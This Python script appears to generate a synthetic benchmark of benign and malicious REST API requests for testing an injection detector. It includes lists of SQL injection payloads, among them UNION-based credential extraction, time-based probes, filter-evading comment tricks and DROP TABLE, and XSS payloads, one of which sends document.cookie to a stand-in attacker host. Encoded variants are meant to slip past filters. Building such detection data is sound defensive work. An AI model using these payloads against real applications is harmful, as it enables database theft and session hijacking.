from __future__ import annotations

import json
import random
from pathlib import Path

_BENIGN_JSON_TEMPLATES = [
    lambda rng, i: (
        "POST",
        "/api/v1/users/register",
        "",
        json.dumps(
            {
                "user": {
                    "username": f"user_{i}_{rng.randint(100, 999)}",
                    "email": f"dev{i}@example.org",
                    "bio": "Backend developer; interested in Go, TypeScript, and PostgreSQL (v16).",
                    "active": True,
                },
                "preferences": {"theme": "dark", "timezone": "Asia/Jakarta", "newsletter": None},
            }
        ),
    ),
    lambda rng, i: (
        "POST",
        "/api/v1/orders",
        "",
        json.dumps(
            {
                "order_id": f"ORD-2026-{10000 + i}",
                "customer": {"name": "Budi Santoso", "tier": "gold"},
                "items": [
                    {"sku": f"ITEM-{rng.randint(10, 99)}", "qty": rng.randint(1, 5), "price": 125000},
                    {"sku": "PKG-02", "qty": 1, "price": 15000},
                ],
                "notes": "Please pack carefully; deliver between 09:00 and 17:00 or leave at reception.",
            }
        ),
    ),
    lambda rng, i: (
        "PUT",
        f"/api/v1/articles/{100 + i}",
        "",
        json.dumps(
            {
                "title": f"Release notes for service v2.{i % 10}",
                "summary": "Updated order validation and android client compatibility (build #42).",
                "tags": ["changelog", "backend", "api-gateway"],
                "published": i % 2 == 0,
            }
        ),
    ),
    lambda rng, i: (
        "GET",
        "/api/v1/products",
        f"category=electronics&brand=asus&sort=price_asc&page={(i % 10) + 1}&limit=20&q=ryzen+laptop+{rng.randint(1, 50)}",
        "",
    ),
    lambda rng, i: (
        "GET",
        "/api/v1/audit/summary",
        f"from=2026-10-01T00:00:00Z&to=2026-11-29T23:59:59Z&status=ok&service=auth-api&req_id=req-{i:04d}",
        "",
    ),
]

_SQLI_PAYLOADS = [
    "' OR '1'='1",
    "\" OR 1=1--",
    "1' UNION SELECT null, username, password FROM users--",
    "0 UNION ALL SELECT @@version, user(), database()--",
    "1'; WAITFOR DELAY '0:0:5'--",
    "1' AND SLEEP(5)--",
    "1' AND BENCHMARK(5000000,MD5(1))--",
    "1'/**/UN/**/ION/**/SE/**/LECT/**/1,2,3--",
    "1'/*!50000OR*/1=1#",
    "admin'--",
    "'; DROP TABLE sessions;--",
    "1' AND extractvalue(1,concat(0x7e,version()))--",
    "1) OR (1=1",
    "1' HAVING 1=1--",
    "1' ORDER BY 10--",
]

_XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<script>fetch('https://attacker.example/?c='+document.cookie)</script>",
    "<img src=x onerror=alert(document.cookie)>",
    "<svg onload=prompt(1)>",
    "<body onfocus=confirm(1) autofocus>",
    "javascript:eval(atob('YWxlcnQoMSk='))",
    "<iframe src=\"javascript:alert(1)\"></iframe>",
    "\"><script>alert('xss')</script>",
    "<details open ontoggle=alert(1)>",
    "<marquee onstart=alert(1)>x</marquee>",
]


def generate_rest_eval_dataset(
    n_benign: int = 250, n_attack: int = 250, seed: int = 42
) -> list[dict]:
    """Generate a balanced synthetic REST JSON and URL query benchmark suite."""
    rng = random.Random(seed)
    records: list[dict] = []

    for i in range(n_benign):
        tmpl = _BENIGN_JSON_TEMPLATES[i % len(_BENIGN_JSON_TEMPLATES)]
        method, path, query_string, body = tmpl(rng, i)
        records.append(
            {
                "method": method,
                "path": path,
                "query_string": query_string,
                "body": body,
                "label": 0,
                "attack_type": "normal",
            }
        )

    for i in range(n_attack):
        is_sqli = (i % 10) < 6  # ~60% SQLi, ~40% XSS
        if is_sqli:
            payload = _SQLI_PAYLOADS[i % len(_SQLI_PAYLOADS)]
            attack_type = "sqli"
        else:
            payload = _XSS_PAYLOADS[i % len(_XSS_PAYLOADS)]
            attack_type = "xss"

        mode = i % 4
        if mode == 0:
            # Nested JSON attack payload
            body = json.dumps(
                {
                    "user": {"id": 100 + i, "search": payload},
                    "meta": {"source": "web-client", "locale": "id-ID"},
                }
            )
            method, path, query_string = "POST", "/api/v1/users/search", ""
        elif mode == 1:
            # JSON unicode-escaped payload (when XSS) or nested array SQLi
            if not is_sqli:
                body = (
                    json.dumps({"comment": {"author": "guest", "text": payload}})
                    .replace("<", "\\u003c")
                    .replace(">", "\\u003e")
                )
            else:
                body = json.dumps({"filters": [{"field": "email", "value": payload}], "limit": 25})
            method, path, query_string = "POST", "/api/v1/comments", ""
        elif mode == 2:
            # Direct URL query parameter attack
            from urllib.parse import quote_plus

            encoded = quote_plus(payload)
            method, path, query_string, body = "GET", "/api/v1/items", f"q={encoded}&sort=asc", ""
        else:
            # Double-URL-encoded attack in query string
            from urllib.parse import quote_plus

            double_encoded = quote_plus(quote_plus(payload))
            method, path, query_string, body = "GET", "/api/v1/orders", f"id={double_encoded}", ""

        records.append(
            {
                "method": method,
                "path": path,
                "query_string": query_string,
                "body": body,
                "label": 1,
                "attack_type": attack_type,
            }
        )

    rng.shuffle(records)
    return records


def main() -> None:
    out_path = Path("data/rest_eval/rest_api_eval.jsonl")
    out_path.parent.mkdir(parents=True, exist_ok=True)
    rows = generate_rest_eval_dataset(n_benign=250, n_attack=250, seed=42)
    with out_path.open("w", encoding="utf-8") as fh:
        for row in rows:
            fh.write(json.dumps(row) + "\n")
    print(f"Wrote {len(rows)} REST eval records to {out_path}")


if __name__ == "__main__":
    main()
